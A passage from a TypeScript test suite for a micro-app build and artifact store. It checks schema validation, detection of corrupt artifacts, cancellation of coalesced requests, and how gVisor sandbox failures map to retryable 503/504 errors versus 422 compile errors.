      `{"m":{"schemaVersion":1,"appId":"app-ext-defs-check","name":"E","description":"E","runtimeVersion":1,"bindings":[{"module":"${em}","fingerprint":"f","paths":["item"],"permissions":["read","write"]}],"dataSources":[]},"b":{"id":"ext-defs","label":"E","description":"E","source":"imported","definition":{"module":"${em}","published":true,"types":{"item":{"schema":"${em}/i","dataFormats":["application/json"]}},"structure":{"item":{}}},"schemas":{"${em}/s":{"$schema":"https://json-schema.org/draft/2020-12/schema","$id":"${em}/s","type":"object","$defs":{"p":{"type":"object","properties":{"externalTitle":{"type":"string"}}}},"allOf":[{"$ref":"#/$defs/p"}]},"${em}/i":{"$schema":"https://json-schema.org/draft/2020-12/schema","$id":"${em}/i","type":"object","allOf":[{"$ref":"${em}/s"}],"properties":{"externalTitle":{"type":"string"}},"additionalProperties":false}}}}`,
    );
    const extTsx = `import React from 'react'; import { useFeature, useStore } from '@enbox/react'; import { AppStore } from './runtime';\nexport default function App(){ const col = useFeature(AppStore).collection('${em}','item'); return <main><button type="button" onClick={() => void col.create.run({ externalTitle: 'ok' })}>A</button>{useStore(col).records.length}</main>; }`;
    const extPkg: AppBuildPackage = {
      manifest: ext.m,
      modules: [{ ...ext.b, paths: protocolPaths(ext.b) }],
      source: { tsx: extTsx, css: '' },
    };
    assert.equal((await store.build(extPkg)).files.length, 10);
    await assert.rejects(
      () => store.build({ ...extPkg, source: { tsx: extTsx.replace('externalTitle', 'bogusUnknownField'), css: '' } }),
      /bogusUnknownField|APP_BUILD_INVALID/i,
    );
    const tmpTpl = join(dir, 'tpl');
    await cp(MICROAPP_TEMPLATE_DIR, tmpTpl, { recursive: true });
    const bStore = mk('broken', { templateDir: tmpTpl });
    await bStore.build(pkg);
    await rm(join(tmpTpl, 'serve.mjs'));
    await assert.rejects(() => bStore.build({ ...pkg, manifest: { ...pkg.manifest, appId: 'app-setup-fail-clean' } }));
    const bDir = join(dir, 'broken', 'app-setup-fail-clean');
    const left = await readdir(join(bDir, (await readdir(bDir))[0]!));
    assert.equal(
      left.some(n => n.startsWith('build-')),
      false,
    );

    const built = await store.build(pkg);
    const corrupt = { ...built, files: built.files.map((f, i) => (i === 0 ? { ...f, data: 12345 } : f)) };
    await writeFile(join(dir, 'art', built.appId, built.versionId, 'artifact.json'), JSON.stringify(corrupt));
    await assert.rejects(() => store.read(built.appId, built.versionId), isCorrupt);
    const rUrl = 'http://builder.invalid/build';
    await assert.rejects(
      () =>
        mk('rb', {
          remoteBuilderUrl: rUrl,
          remoteBuilderFetch: async () => Response.json({ ok: true, artifact: corrupt }),
        }).build(pkg),
      isCorrupt,
    );

    const assertCoal = async (mkCall: (w: (s?: AbortSignal) => Promise<void>) => any, re: RegExp) => {
      const defer = () => {
        let resolve = () => {};
        return { promise: new Promise<void>(r => (resolve = r)), resolve };
      };
      let started = defer();
      const st = { calls: 0, aborted: false, release: () => {} };
      const wait = (s?: AbortSignal) =>
        new Promise<void>((r, j) => {
          st.calls += 1;
          st.release = r;
          s?.addEventListener('abort', () => ((st.aborted = true), j(s.reason ?? new Error('aborted'))), {
            once: true,
          });
          started.resolve();
        });
      const call = mkCall(wait);
      const ab = (ac: any, p: any, m: string, r: RegExp) => (ac.abort(new Error(m)), assert.rejects(() => p, r));
      const [a1, a2, a3, a4] = [0, 1, 2, 3].map(() => new AbortController());
      const [p1, p2] = [call('k1', a1!.signal), call('k1', a2!.signal)];
      await started.promise;
      await ab(a1, p1, 'caller-1-cancelled', re);
      assert.deepEqual([st.calls, st.aborted], [1, false]);
      st.release();
      assert.ok(await p2);
      started = defer();
      const [p3, p4] = [call('k2', a3!.signal), call('k2', a4!.signal)];
      await started.promise;
      await ab(a3, p3, 'c3', /c3|cancelled/);
      assert.deepEqual([st.aborted, (await ab(a4, p4, 'c4', /c4|cancelled/), st.aborted)], [false, true]);
    };
    const artifact = { ...built, verification: VERIFIED_SUMMARY };
    const pkg2 = { ...pkg, manifest: { ...pkg.manifest, appId: 'app-coalesce-all-abort' } };
    await assertCoal(w => {
      const s = mk('coal', {
        remoteBuilderUrl: rUrl,
        remoteBuilderFetch: async (_u: any, i?: RequestInit) => (
          await w(i?.signal ?? undefined), Response.json({ ok: true, artifact })
        ),
      });
      return (k: string, signal: AbortSignal) => s.build(k === 'k1' ? pkg : pkg2, { signal });
    }, /caller-1-cancelled/);
    const dnsLookup = async () => [{ address: '93.184.216.34', family: 4 as const }];
    await assertCoal(w => {
      const ds = new AppDataSources({
        dnsLookup,
        transport: async (u: URL, s?: AbortSignal) => (
          await w(s), { body: JSON.stringify({ ok: u.pathname }), contentType: 'application/json' }
        ),
      });
      return (k: string, s: AbortSignal) =>
        ds.read({ id: k, label: k, url: `https://api.example.com/${k}`, format: 'json' }, {}, s);
    }, /cancelled/);
  });
});

test('MicroAppArtifactStore classifies build_mjs sandbox infra failures and exit 128 as retryable 503/504 instead of APP_BUILD_INVALID', async () => {
  await withTempDir('briand-build-infra-errors-', async dir => {
    const pkg = sampleAppPackage();

    // 1. WorkerSandboxSecurityError('SANDBOX_EXEC_ERROR') -> APP_BUILDER_UNAVAILABLE (503).
    const execErrStore = makeStore(join(dir, 'exec-err'), {
      capturePreviews: false,
      sandboxExecutor: async () => {
        throw new WorkerSandboxSecurityError('gVisor sandbox failed to start.', 'SANDBOX_EXEC_ERROR', 500);
      },
    });
    await assert.rejects(
      () => execErrStore.build(pkg),
      (err: unknown) =>
        err instanceof MicroAppBuildError && err.code === 'APP_BUILDER_UNAVAILABLE' && err.status === 503,
    );

    // 2. WorkerSandboxSecurityError('SANDBOX_TIMEOUT') -> APP_VERIFICATION_TIMEOUT (504).
    const timeoutStore = makeStore(join(dir, 'timeout-err'), {
      capturePreviews: false,
      sandboxExecutor: async () => {
        throw new WorkerSandboxSecurityError('Sandbox command timed out after 60000ms.', 'SANDBOX_TIMEOUT', 408);
      },
    });
    await assert.rejects(
      () => timeoutStore.build(pkg),
      (err: unknown) =>
        err instanceof MicroAppBuildError && err.code === 'APP_VERIFICATION_TIMEOUT' && err.status === 504,
    );

    // 3. Defense-in-depth exitCode === 128 -> APP_BUILDER_UNAVAILABLE (503) without leaking runsc stderr.
    const exit128Store = makeStore(join(dir, 'exit-128'), {
      capturePreviews: false,
      sandboxExecutor: async (workDir, cmd, opts) => ({
        command: [...cmd],
        cwd: workDir,
        exitCode: 128,
        stdout: '',
        stderr:
          'running container: starting container: urpc method "containerManager.SetNetworkArgs" failed: connection reset by peer',
        durationMs: 42,
        isolationMode: 'gvisor-runsc',
        profile: opts.profile,
      }),
    });
    await assert.rejects(
      () => exit128Store.build(pkg),
      (err: unknown) =>
        err instanceof MicroAppBuildError &&
        err.code === 'APP_BUILDER_UNAVAILABLE' &&
        err.status === 503 &&
        !err.message.includes('SetNetworkArgs'),
    );

    // 4. Genuine app compile failure (exitCode === 1) still maps to APP_BUILD_INVALID (422).
    const compileErrStore = makeStore(join(dir, 'compile-err'), {
      capturePreviews: false,
      sandboxExecutor: async (workDir, cmd, opts) => ({
        command: [...cmd],
        cwd: workDir,
        exitCode: 1,
        stdout: '',
        stderr: "App.tsx line 1: Cannot find name 'brokenSymbol'",
        durationMs: 25,
        isolationMode: 'gvisor-runsc',
        profile: opts.profile,
      }),
    });
    await assert.rejects(
      () => compileErrStore.build(pkg),
      (err: unknown) =>
        err instanceof MicroAppBuildError &&
        err.code === 'APP_BUILD_INVALID' &&
        err.status === 422 &&
        /brokenSymbol/.test(err.message),
    );

    // 5. Caller AbortSignal aborts cleanly instead of being rewritten to APP_BUILDER_UNAVAILABLE.
    const ac = new AbortController();
    const abortStore = makeStore(join(dir, 'abort-err'), {
      capturePreviews: false,
      sandboxExecutor: async () => {
        ac.abort(new Error('caller cancelled'));
        throw new WorkerSandboxSecurityError('Sandbox command aborted.', 'SANDBOX_ABORTED', 499);
      },
    });
    await assert.rejects(
      () => abortStore.build(pkg, { signal: ac.signal }),
      (err: unknown) => !(err instanceof MicroAppBuildError) && /caller cancelled/i.test(String(err)),
    );

    // 6. Real BRIAND_REQUIRE_STRONG_SANDBOX=1 without a strong isolator maps cleanly to APP_BUILDER_UNAVAILABLE (503).
    const prevStrong = process.env.BRIAND_REQUIRE_STRONG_SANDBOX;
    const prevSock = process.env.BRIAND_SANDBOX_SOCKET;
    process.env.BRIAND_REQUIRE_STRONG_SANDBOX = '1';
    process.env.BRIAND_SANDBOX_SOCKET = join(dir, 'nonexistent.sock');
    try {
      const strongStore = makeStore(join(dir, 'strong-missing'), { capturePreviews: false });
      await assert.rejects(
        () => strongStore.build(pkg),
        (err: unknown) =>
          err instanceof MicroAppBuildError && err.code === 'APP_BUILDER_UNAVAILABLE' && err.status === 503,
      );
    } finally {
      if (prevStrong === undefined) delete process.env.BRIAND_REQUIRE_STRONG_SANDBOX;
      else process.env.BRIAND_REQUIRE_STRONG_SANDBOX = prevStrong;
      if (prevSock === undefined) delete process.env.BRIAND_SANDBOX_SOCKET;
      else process.env.BRIAND_SANDBOX_SOCKET = prevSock;
    }
  });
});
